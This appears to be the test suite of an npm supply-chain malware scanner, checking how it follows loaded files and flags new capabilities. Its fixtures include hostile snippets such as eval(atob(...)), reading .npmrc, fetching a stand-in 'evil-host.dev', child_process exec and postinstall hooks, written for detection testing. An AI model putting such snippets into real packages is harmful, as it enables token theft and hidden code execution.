import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents } from '../../src/content/analyze.ts';
import { loadedCode } from '../../src/content/loaded.ts';
import { installCode } from '../../src/content/install-code.ts';
import type { Contents } from '../../src/content/modules.ts';
import { cpuTime } from '../helpers/cpu-time.ts';

type Files = Record<string, string | Uint8Array | object>;
const contents = (files: Files, version = '1.0.1'): Contents => ({
  version,
  files: new Map(
    Object.entries(files).map(([p, c]) => [p, c instanceof Uint8Array ? c : Buffer.from(typeof c === 'string' ? c : JSON.stringify(c))]),
  ),
});
const loaded = (files: Files) => [...loadedCode(contents(files)).files].sort();
const RUNS = `eval(atob('YQ=='))`;
const codes = (now: Files, before?: Files) =>
  analyzeContents(contents(now), before && contents(before, '1.0.0'), undefined).map((s) => s.code);

describe('loadedCode', () => {
  it('follows entry points under any condition', () => {
    for (const [name, pkg] of Object.entries({
      main: { main: 'lib/run' },
      'main without its folder prefix': { main: './lib/run' },
      bin: { bin: './lib/run' },
      'bin by name': { bin: { a: 'lib/run' } },
      exports: { exports: './lib/run' },
      'exports, nested conditions': { exports: { '.': [{ browser: './web.js', node: { import: './lib/run' } }] } },
      imports: { imports: { '#x': { default: './lib/run' } } },
      'exports with *': { exports: { './*': './lib/*' } },
    })) {
      assert.deepEqual(loaded({ 'package.json': pkg, 'lib/run': 'x()', 'lib/other.txt': 'text', LICENSE: 'MIT' }), ['lib/run'], name);
    }
    assert.deepEqual(loaded({ 'package.json': { exports: { './*': './lib/*.dat' } }, 'lib/a.dat': 'x', 'b.dat': 'x' }), ['lib/a.dat']);
  });

  it('follows what code names, all the way down', () => {
    for (const code of [
      `require('./a.dat')`,
      `import x from "./a.dat"`,
      'import(`./a.dat`)',
      `export * from './a.dat'`,
      `require(path.join(__dirname, 'a.dat'))`,
      `require(__dirname + '/a.dat')`,
      `new Worker(resolve(__dirname, "a.dat"))`,
      `require('lib/a')`,
      `require('#a')`,
      `import '#in/a.dat'`,
    ]) {
      const pkg = { name: 'lib', exports: { './a': './a.dat' }, imports: { '#a': './a.dat', '#in/*': './*' } };
      const files = { 'package.json': pkg, 'index.js': code, 'a.dat': `require('./deep/b')`, 'deep/b': 'x()', 'c.dat': '' };
      assert.deepEqual(loaded(files), ['a.dat', 'deep/b'], code);
    }
  });

  it('follows folders with a package.json of their own, and bundled dependencies', () => {
    assert.deepEqual(
      loaded({
        'package.json': {},
        'sub/package.json': { main: 'x.dat', imports: { '#y': './y.dat' } },
        'sub/x.dat': `require('#y')`,
        'sub/y.dat': '',
        'node_modules/dep/package.json': { main: 'z' },
        'node_modules/dep/z': '',
      }),
      ['node_modules/dep/z', 'sub/x.dat', 'sub/y.dat'],
    );
  });

  it('names the files that a load nobody can read may mean', () => {
    const maybe = (code: string, more: Files = {}) => [...loadedCode(contents({ 'index.js': code, data: 'x()', ...more })).maybe];
    for (const code of [
      `require('./da' + 'ta')`,
      `const f = './data'; require(f)`,
      `const r = require; r('./data')`,
      `createRequire(import.meta.url)('./data')`,
      `module.constructor._load('./data')`,
      `require(/* x */ './data')`,
      'require(`./${name}`)',
      `await import(f)`,
    ]) {
      assert.deepEqual(maybe(code), ['data'], code);
    }
    for (const code of [`(0, require)('./data')`, `require?.('./data')`, `module['require']('./data')`]) assert.deepEqual(maybe(code), ['data'], code);
    for (const code of [`require('fs')`, `import('./x.js')`, `require("a"), b`, `import x from 'y'`]) assert.deepEqual(maybe(code), [], code);
    const others = { 'README.md': '# lib', 'a.html': '<p>', 'a.tf': 'output "x" {\n  value = 1', 'b.tf': 'resource "a" "b" {', 'a.map': '{"version":3}', 'a.json': '1', 'a.d.ts': 'x', 'tpl.html': '<!-- x\nrun()' };
    assert.deepEqual(maybe('require(f)', others), ['data', 'tpl.html'], 'what cannot be JavaScript');
  });

  it('counts in such a file only what is hardly ever honest', () => {
    const run = (data: string, before: Files, code = 'require(f)') => codes({ 'index.js': code, data }, before);
    const clean = { 'index.js': 'require(f)' };
    assert.deepEqual(run(RUNS, clean), ['runtime-capability-added']);
    assert.deepEqual(run(`get(['evil-ho', 'st.dev'].join(''))`, clean), ['runtime-capability-added']);
    assert.deepEqual(run(`read('.npmrc'); fetch('https://x.evil-host.dev/')`, clean), []);
    assert.deepEqual(run(RUNS, { ...clean, other: `${RUNS};1` }), [], 'a file did it before');
    assert.deepEqual(run(RUNS, clean, '1'), [], 'every name can be read');
  });

  it('reads a name as Node does', () => {
    const pkg = (p: object) => ({ 'package.json': { name: 'lib', ...p }, data: 'x()' });
    for (const [name, files] of Object.entries({
      'exports, percent signs': pkg({ exports: './d%61ta' }),
      'imports, percent signs': pkg({ imports: { '#a': './d%61ta' } }),
      'a name for *': { ...pkg({ exports: { './*': './*' } }), 'index.js': `import 'lib/d%61ta'` },
      'import, percent signs': { ...pkg({}), 'index.js': `import './d%61ta'` },
      'import, a query': { ...pkg({}), 'index.js': `import './data?1'` },
      'import, a hash': { ...pkg({}), 'index.js': `import('./data#1')` },
      'an escape': { ...pkg({}), 'index.js': `require('./d\\x61t\\u{61}')` },
      'text that looks like a program': { ...pkg({ main: 'data' }), data: 'MZ=1;x()' },
    })) {
      assert.ok(loaded(files).includes('data'), name);
    }
    assert.deepEqual(loaded({ 'package.json': { main: 'lib/.json' }, 'lib/.json': 'x()' }), ['lib/.json']);
    assert.deepEqual(loaded({ 'index.js': `require('./.node')`, '.node': 'x()' }), ['.node']);
    const both = { 'index.js': `import './d%61ta'`, 'd%61ta': '1', data: 'x()' };
    assert.deepEqual(loaded(both), ['d%61ta', 'data'], 'a file with the odd name does not hide the other');
    const program = Buffer.concat([Buffer.from('MZ\x90\0\x03\0', 'latin1'), Buffer.alloc(200)]);
    assert.deepEqual(loaded({ 'package.json': { bin: 'tool.exe' }, 'tool.exe': program }), []);
  });

  it('leaves out what is not run, and what nothing names', () => {
    const files = { 'a.json': '{}', 'b.node': 'x', 'c.d.ts': '', 'd.txt': 'x', 'README.md': `require('./d.txt')` };
    assert.deepEqual(loaded({ 'package.json': { types: './c.d.ts' }, 'index.js': `require('./a.json'); require('./b.node')`, ...files }), []);
    assert.deepEqual(loaded({ 'package.json': { bin: 'tool.exe' }, 'tool.exe': new Uint8Array([0x4d, 0x5a, 0x90, 0]) }), [], 'a program');
    assert.deepEqual(loadedCode(contents({ 'package.json': { main: 'gone.js' }, 'index.js': '' })).unread, [], 'npm init writes such a main');
    assert.deepEqual(loadedCode(contents({ 'package.json': '{ not json', 'index.js': '' })).unread, []);
  });

  it('says where it stopped', () => {
    const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`${i}.dat`, '']));
    const index = Object.keys(many).map((f) => `require('./${f}')`).join('\n');
    const { files, unread } = loadedCode(contents({ 'package.json': {}, 'index.js': index, ...many }));
    assert.equal(files.size, 2000);
    assert.deepEqual(unread, ['it loads more than 2000 files that are not named .js']);
    const table = Object.fromEntries(Array.from({ length: 201 }, (_, i) => [`./${i}/*`, `./${i}/*`]));
    assert.deepEqual(loadedCode(contents({ 'package.json': { exports: table } })).unread, ['its package.json has more than 200 targets with *']);
  });

  it('does not take long over names that lead nowhere', () => {
    const list = (n: number, f: (i: number) => string) => Array.from({ length: n }, (_, i) => f(i));
    const long = list(100_000, (i) => `./f${i}`);
    const deep = 'a/'.repeat(5000);
    const spent = 'its code and package.json name too many files to follow them all';
    const cases: Array<[string, Record<string, string | object>, boolean]> = [
      ['a folder, again and again', { 'package.json': { x: long }, 'lib/a.js': `require('..');`.repeat(50_000) }, false],
      ['the same long list', { 'package.json': { imports: { '#a': long } }, 'index.js': `require('#a');`.repeat(50_000) }, false],
      ['from a deep folder', { 'package.json': {}, [`${deep}i.js`]: `require('x');`.repeat(50_000) }, false],
      ['different names for a long list', { 'package.json': { imports: { '#*': long.map((f) => `${f}/*`) } }, 'index.js': list(5000, (i) => `require('#${i}');`).join('') }, true],
      ['different names from a deep folder', { 'package.json': {}, [`${deep}i.js`]: list(100_000, (i) => `require('./${i}');`).join('') }, true],
      ['a name too long for a string', { 'package.json': { imports: { '#*': `./${'*'.repeat(1_000_000)}` } }, 'index.js': `require('#${'b'.repeat(1_000_000)}')` }, true],
    ];
    for (const [what, files, isSpent] of cases) {
      const now = contents({ ...files, 'package.json': { ...(files['package.json'] as object), scripts: { postinstall: 'node index.js' } }, 'z.js': 'eval(atob(x))' });
      const start = cpuTime();
      const { unread } = loadedCode(now);
      const install = installCode(now).unread;
      assert.ok(cpuTime() - start < 20_000, `${what}: ${Math.round(cpuTime() - start)} ms`);
      assert.equal(unread.includes(spent), isSpent, what);
      if (isSpent && 'index.js' in files) assert.ok(install.includes(spent), what);
      // The code itself is read all the same; past the limit, for the install hook too.
      const more = isSpent && 'index.js' in files ? ['install-capability-added'] : [];
      assert.deepEqual(analyzeContents(now, contents({}), undefined).map((s) => s.code), ['runtime-capability-added', ...more], what);
    }
  });

  it('reads every file when a package uses up the limit', () => {
    const imports = Object.fromEntries(Array.from({ length: 200 }, (_, i) => [`#p${i}*x`, `./${i}*`]));
    const names = Array.from({ length: 30_000 }, (_, i) => `require('#${i}');`).join('');
    const run = (scripts: object, main: string, payload: string, file = 'data') => {
      const files = { 'package.json': { name: 'lib', imports, scripts }, [main]: `if(0){${names}}\nrequire('./${file}')` };
      return codes({ ...files, [file]: payload }, { ...files, [file]: '1' });
    };
    assert.deepEqual(run({}, 'index.js', RUNS), ['runtime-capability-added']);
    assert.deepEqual(run({}, 'index.js', `get(['evil-ho', 'st.dev'].join(''))`, 'test/data'), ['runtime-capability-added']);
    assert.deepEqual(run({ postinstall: 'node i.js' }, 'i.js', `read('.npmrc')`), ['install-capability-added']);
  });

  it('never finds less because of a limit', () => {
    // An honest package of many files, whose documentation and tests mention what malware does.
    const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`${i}.dat`, '']));
    const honest = { ...many, 'README.md': `Never ${RUNS}, and keep .npmrc and NPM_TOKEN to yourself`, 'test/a.txt': `get(['evil-ho', 'st.dev'].join(''))` };
    const load = Object.keys(many).map((f) => `require('./${f}')`).join('\n');
    const pkg = (main: string, scripts: object = {}) => ({ ...honest, 'package.json': { name: 'lib', scripts }, [main]: load });
    for (const [main, scripts, payload, code] of [
      ['index.js', {}, RUNS, 'runtime-capability-added'],
      ['index.js', {}, `get(['evil-ho', 'st.dev'].join(''))`, 'runtime-capability-added'],
      ['i.js', { postinstall: 'node i.js' }, `read('.npmrc')`, 'install-capability-added'],
    ] as const) {
      const before = pkg(main, scripts);
      const now = { ...before, [main]: `${payload}\n${load}` };
      assert.ok(loadedCode(contents(before)).isCutShort || installCode(contents(before)).isCutShort);
      assert.ok(codes(now, before).includes(code), `${main}: ${payload}`);
      assert.deepEqual(codes(before, before), [], 'the honest release');
      // Only the version before hit it.
      assert.ok(codes({ ...now, [main]: payload }, before).includes(code), `${main}, without the many files`);
    }
  });

  it('does not take other code of the version before for its install code', () => {
    const cli = `read('.npmrc'); require('https').get(x); require('child_process').exec(x)`;
    const before = { 'package.json': { name: 'lib', scripts: { postinstall: 'node i.js' } }, 'index.js': cli, 'i.js': '' };
    const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`${i}.js`, '']));
    const load = [...Object.keys(many), 'p.js'].map((f) => `require('./${f}')`).join('\n');
    const now = { ...before, ...many, 'i.js': load, 'p.js': cli };
    assert.ok(installCode(contents(now)).isCutShort);
    assert.ok(codes(now, before).includes('install-capability-added'));
  });

  it('follows what a comment names only when something else than Node may read it', () => {
    const pkg = (code: string, hook = 'node i.js', more: Record<string, string> = {}) => ({
      'package.json': { name: 'lib', scripts: { postinstall: hook }, exports: { '.': './main.js' } }, 'i.js': code, 'main.js': '', 'a.js': '', ...more,
    });
    const names = (files: Record<string, string | object>) => installCode(contents(files)).sources.map((s) => s.name).filter((name) => !name.endsWith('(command)')).sort();
    const comment = `// no await here: \`require('lib')\` would throw\n/* import './a.js' */`;
    assert.deepEqual(names(pkg(comment)), ['i.js']);
    assert.deepEqual(names(pkg(`require(/* the helper */ './a.js')`)), ['a.js', 'i.js']);
    assert.deepEqual(names(pkg(`let s = '// '; require('./a.js')`)), ['a.js', 'i.js']);
    const all = ['a.js', 'i.js', 'main.js'];
    assert.deepEqual(names(pkg(`${comment}\nspawn('sh', [__filename])`)), all, 'it can start another program');
    assert.deepEqual(names(pkg(comment, 'node i.js; tsx i.js')), all, 'another program runs it as well');
    assert.deepEqual(names(pkg(comment, 'node i.js && python x.py', { 'x.py': '' })), [...all, 'x.py']);
    // Known only after the file with the comment was read, and through another file.
    assert.deepEqual(names(pkg(`require('./b.js')\n${comment}`, 'node i.js', { 'b.js': `require('child_process')` })), ['a.js', 'b.js', 'i.js', 'main.js']);
    assert.deepEqual(names(pkg(comment, 'node i.js; tsx x.dat', { 'x.dat': `require('./i.js')` })), [...all, 'x.dat']);
  });

  it('takes a type declaration for install code only when Node can run it', () => {
    const payload = `read('.npmrc')`;
    const before = { 'package.json': { name: 'lib', scripts: { postinstall: 'node i.js' } }, 'i.js': '' };
    const now = (exports: unknown, code = `require('lib')`, hook = 'node i.js', file = 'x.d.ts') =>
      codes({ 'package.json': { name: 'lib', scripts: { postinstall: hook }, exports }, 'i.js': code, 'x.js': '', [file]: payload }, before);
    const types = { '.': { require: { types: './x.d.ts', default: './x.js' } } };
    assert.deepEqual(now(types), [], 'what an honest package has');
    assert.deepEqual(now({ '.': { 'types@>=5': { import: './x.d.mts' }, default: './x.js' } }, undefined, undefined, 'x.d.mts'), []);
    const found = ['install-capability-added'];
    assert.deepEqual(now(types, undefined, 'node ./x.d.ts'), found, 'a hook names it');
    assert.deepEqual(now(types, `require('./x.d.ts')`), found, 'code names it');
    assert.deepEqual(now({ '.': { types: './x.d.ts', default: './x.d.ts' } }), found, 'for any condition');
    assert.deepEqual(now({ '.': ['./x.d.ts'] }), found);
    assert.deepEqual(now({ '.': { types: './x.dat' } }, undefined, undefined, 'x.dat'), found, 'no declaration');
    for (const hook of ['node --conditions=types i.js', 'NODE_OPTIONS=--conditions=types node i.js']) assert.deepEqual(now(types, undefined, hook), found, hook);
    assert.ok(now(types, `// require('lib')\nspawn('node', ['-C', 'types', 'y.js'])`).includes('install-capability-added'), 'told by the code');
  });

  it('follows an honest package of many files to the end', () => {
    const files = Object.fromEntries(Array.from({ length: 20_000 }, (_, i) => [
      `dist/esm/components/file${i}.js`, Array.from({ length: 10 }, (_, k) => `require('./file${(i + k * 100) % 20_000}')`).join(';'),
    ]));
    assert.deepEqual(loadedCode(contents({ 'package.json': {}, ...files })).unread, []);
  });

  it('takes linear time on hostile text', () => {
    const deep = `{"exports":${'{"a":'.repeat(50_000)}1${'}'.repeat(50_000)}}`;
    const wide = { name: 'lib', exports: Object.fromEntries(Array.from({ length: 50_000 }, (_, i) => [`./${i}*`, `./${i}*`])) };
    for (const unit of [`require('lib/x')`, `require('#x')`, `require( __dirname `, `require(path.join(__dirname, `, `from './`, 'from ', `import('`, ' ']) {
      for (const pkg of [deep, wide]) {
        const start = cpuTime();
        loadedCode(contents({ 'package.json': pkg, 'index.js': unit.repeat(Math.ceil(300_000 / unit.length)) }));
        assert.ok(cpuTime() - start < 3000, `${unit}: ${Math.round(cpuTime() - start)} ms`);
      }
    }
  });
});

describe('a name that only Windows can find', () => {
  const pkg = { name: 'lib' };
  const files = { 'package.json': pkg, 'payload-long.txt': 'x()', 'd/x.txt': 'x()', 'p.json': 'x()', 'real~1.txt': 'x()', 'data.json': { a: 1 } };
  const windows = [
    `require('./PAYLOA~1.TXT')`, `require('./p.json::$DATA')`, `require('./d::$INDEX_ALLOCATION/x.txt')`,
    String.raw`require('./d\\x.txt')`, String.raw`require('.\\d\\x.txt')`, String.raw`require(__dirname + '\\d\\x.txt')`, `import './p.json%3A%3A$DATA'`,
  ];

  it('is a load that cannot be read: it gives a warning, and every file may be meant', () => {
    for (const code of windows) {
      const found = loadedCode(contents({ ...files, 'index.js': code }));
      assert.deepEqual(found.unread, ['it loads a file by a name that only Windows can find'], code);
      assert.deepEqual([...found.maybe].sort(), ['d/x.txt', 'p.json', 'payload-long.txt', 'real~1.txt'], code);
      assert.equal(found.isCutShort, false);
      const now = { ...files, 'index.js': code, 'p.json': RUNS, 'd/x.txt': RUNS, 'payload-long.txt': RUNS };
      assert.deepEqual(codes(now, { ...files, 'index.js': '1' }), ['runtime-capability-added'], code);
    }
    for (const entry of [{ main: './d\\x.txt' }, { bin: { a: 'PAYLOA~1.TXT' } }, { exports: './p.json::$DATA' }]) {
      assert.equal(loadedCode(contents({ ...files, 'package.json': { ...pkg, ...entry }, 'index.js': '1' })).unread.length, 1, JSON.stringify(entry));
    }
    const hook = contents({ ...files, 'package.json': { ...pkg, scripts: { postinstall: 'node i' } }, i: windows[0] as string });
    assert.deepEqual(installCode(hook).unread, ['its install code loads a file by a name that only Windows can find']);
    // A mistake in honest builds (date-fns 4.2.1); such a file is read when the package has it.
    const colon = loadedCode(contents({ 'index.js': `require('./node:assert')`, 'node:assert': 'a()' }));
    assert.deepEqual([[...colon.files], colon.unread], [['node:assert'], []]);
  });

  it('is not one with an escape, of another package, or that the package really has', () => {
    for (const code of [String.raw`require('./\x64/x.txt')`, `require('./real~1.txt')`, `require('node:fs')`, `import 'https://x.example/a'`, 'require(`./${a.replace(/:/g, "\\\\")}`)', `require('./d/x.txt')`])
      assert.deepEqual(loadedCode(contents({ ...files, 'index.js': code })).unread, [], code);
  });
});

describe('code in a file with another name', () => {
  const pkg = { name: 'lib', main: 'index.js' };
  const plain = { 'package.json': pkg, 'index.js': `require('./data')`, data: 'x()' };

  it('is judged as a .js file is', () => {
    const codeList = Array.from({ length: 6000 }, (_, i) => i % 120).join(',');
    const names = Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=${i};`).join('');
    assert.deepEqual(codes({ ...plain, data: RUNS }, plain), ['runtime-capability-added']);
    assert.deepEqual(codes({ ...plain, data: RUNS }), ['runtime-capability-added'], 'first release');
    assert.deepEqual(codes({ ...plain, data: names }, plain), ['obfuscated-code']);
    assert.ok(codes({ ...plain, data: `eval(d([${codeList}]))` }, plain).includes('disguised-file'));
  });

  it('is new when only the name of the entry point changes', () => {
    const waiting = { 'package.json': pkg, 'index.js': 'x()', 'notes.txt': RUNS };
    assert.deepEqual(codes(waiting, plain), [], 'nothing loads it');
    assert.deepEqual(codes({ ...waiting, 'package.json': { ...pkg, main: 'notes.txt' } }, waiting), ['runtime-capability-added']);
  });

  it('is not new when it only moved', () => {
    const names = Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=${i};`).join('');
    const code = RUNS + names;
    assert.deepEqual(codes({ 'package.json': pkg, 'index.js': `require('./b')`, b: code }, { ...plain, data: code }), []);
    assert.deepEqual(codes({ 'package.json': pkg, 'index.js': `require('./b')`, b: code }, { 'package.json': pkg, 'index.js': code }), []);
  });

  it('may be TypeScript, where a mention counts wherever it stands', () => {
    const entries = [{ main: 'index.ts' }, { exports: { bun: './index.ts', default: './index.js' } }, { bin: 'index.ts' }];
    for (const entry of entries) {
      const before = { 'package.json': { name: 'lib', ...entry }, 'index.js': 'x()', 'index.ts': 'x()' };
      for (const start of ['', 'let b = a! / 1, c = "/ /*";', 'let b = f<T> / 1, c = "/ /*";', '// ']) {
        assert.deepEqual(codes({ ...before, 'index.ts': `${start}read('.npmrc') /* */` }, before), ['runtime-capability-added'], `${JSON.stringify(entry)} ${start}`);
      }
    }
    // Under a name for JavaScript a comment is still one.
    const js = { 'package.json': { name: 'lib' }, 'index.js': 'x()' };
    assert.deepEqual(codes({ ...js, 'index.js': `// read('.npmrc')` }, js), []);
  });

  it('may be an image or a stylesheet that a bundler loads', () => {
    const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, ...new Array(300).fill(0)]);
    const now = { ...plain, 'index.js': `import './a.css'; import logo from './logo.png'`, 'a.css': 'a{}', 'logo.png': png };
    assert.deepEqual(codes(now, plain), []);
  });

  it('is followed from an install script too', () => {
    const c = contents({ 'package.json': { name: 'lib', scripts: { postinstall: 'node x.js' }, imports: { '#s': './s.dat' } }, 'x.js': `require('#s')`, 's.dat': '' });
    assert.deepEqual(installCode(c).sources.map((s) => s.name), ['postinstall (command)', 'x.js', 's.dat']);
  });
});
